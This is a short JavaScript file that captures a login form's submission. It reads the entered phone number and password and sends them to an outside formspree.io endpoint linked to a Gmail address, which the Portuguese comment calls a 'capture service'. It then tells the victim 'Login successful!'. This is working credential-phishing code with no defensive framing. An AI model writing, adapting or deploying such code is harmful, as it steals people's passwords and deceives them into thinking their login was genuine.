document.getElementById('login-form').addEventListener('submit', function(event) {
    event.preventDefault();
    var phoneNumber = document.getElementById('phone_number').value;
    var password = document.getElementById('password').value;

    // Enviar os dados para um endereço de e-mail ou serviço de captura
    fetch('https://formspree.io/lolala30067@gmail.com', {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
        },
        body: JSON.stringify({ phone_number: phoneNumber, password: password }),
    })
    .then(response => response.json())
    .then(data => {
        console.log('Success:', data);
        alert('Login successful!');
    })
    .catch((error) => {
        console.error('Error:', error);
        alert('Login failed. Please try again.');
    });
});